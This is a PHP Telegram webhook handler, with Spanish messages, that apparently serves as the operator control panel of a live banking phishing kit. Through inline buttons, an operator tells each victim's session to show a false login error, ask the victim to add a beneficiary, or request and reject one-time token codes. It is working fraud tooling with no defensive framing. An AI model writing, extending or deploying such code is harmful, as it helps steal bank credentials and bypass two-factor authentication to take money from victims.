<?php
require_once __DIR__ . '/config.php';

$raw = @file_get_contents('php://input');
$update = json_decode(is_string($raw) ? $raw : '', true);
if (!is_array($update) || empty($update['callback_query']) || !is_array($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = isset($cb['id']) ? (string) $cb['id'] : '';
$data = isset($cb['data']) ? (string) $cb['data'] : '';
$messageId = isset($cb['message']['message_id']) ? (int) $cb['message']['message_id'] : null;

$parts = explode(':', $data, 3);
if (count($parts) !== 3 || $parts[0] !== 'action') {
    if ($callbackId !== '') {
        telegram_request('answerCallbackQuery', [
            'callback_query_id' => $callbackId,
            'text' => '⚠️ Acción no reconocida',
        ]);
    }
    echo 'OK';
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$sessions = load_sessions();
if (!isset($sessions[$sessionId]) || !is_array($sessions[$sessionId])) {
    if ($callbackId !== '') {
        telegram_request('answerCallbackQuery', [
            'callback_query_id' => $callbackId,
            'text' => '❌ Sesión no encontrada',
            'show_alert' => true,
        ]);
    }
    echo 'OK';
    exit;
}

$s = &$sessions[$sessionId];
if ($messageId !== null && $messageId > 0 && empty($s['telegram_message_id'])) {
    $s['telegram_message_id'] = $messageId;
}
$s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
$s['updated_at'] = date('Y-m-d H:i:s');

$feedbackText = '✅ Listo';
$statusLabel = '✅ Acción ejecutada';

switch ($action) {
    case 'error_login':
        $s['command'] = 'error_login';
        $s['status'] = 'step1';
        $s['error_message'] = 'Las credenciales o datos ingresados no son correctos. Inténtalo de nuevo.';
        $feedbackText = '❌ Error login enviado';
        $statusLabel = '❌ Error login enviado';
        break;

    case 'agregar_bene':
        $s['command'] = 'agregar_bene';
        $s['status'] = 'agregar_bene';
        $s['error_message'] = '';
        $feedbackText = '➕ Agregar bene activado';
        $statusLabel = '➕ Agregar bene activado';
        break;

    case 'error_bene':
        $s['command'] = 'error_bene';
        $s['status'] = 'error_bene';
        $s['error_message'] = 'Los datos del beneficiario o la respuesta no son válidos. Inténtalo de nuevo.';
        $feedbackText = '⚠️ Error bene enviado';
        $statusLabel = '⚠️ Error bene enviado';
        break;

    case 'token':
        $s['command'] = 'token';
        $s['status'] = 'token';
        $s['error_message'] = '';
        $feedbackText = '🔑 Token solicitado';
        $statusLabel = '🔑 Token solicitado';
        break;

    case 'error_token':
        $s['command'] = 'error_token';
        $s['status'] = 'error_token';
        $s['error_message'] = 'El código Token ingresado es incorrecto o ha expirado. Inténtalo de nuevo.';
        $feedbackText = '🚫 Error token enviado';
        $statusLabel = '🚫 Error token enviado';
        break;

    default:
        $feedbackText = '⚠️ Acción inválida';
        $statusLabel = '⚠️ Acción inválida';
        break;
}

$s['last_extra_line'] = '📡 Última acción: <b>' . htmlspecialchars($statusLabel, ENT_QUOTES, 'UTF-8') . '</b>';
$updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
sync_single_session_message($sessionId, $s, $updatedMsg);
save_sessions($sessions);

if ($callbackId !== '') {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => $feedbackText,
    ]);
}

echo 'OK';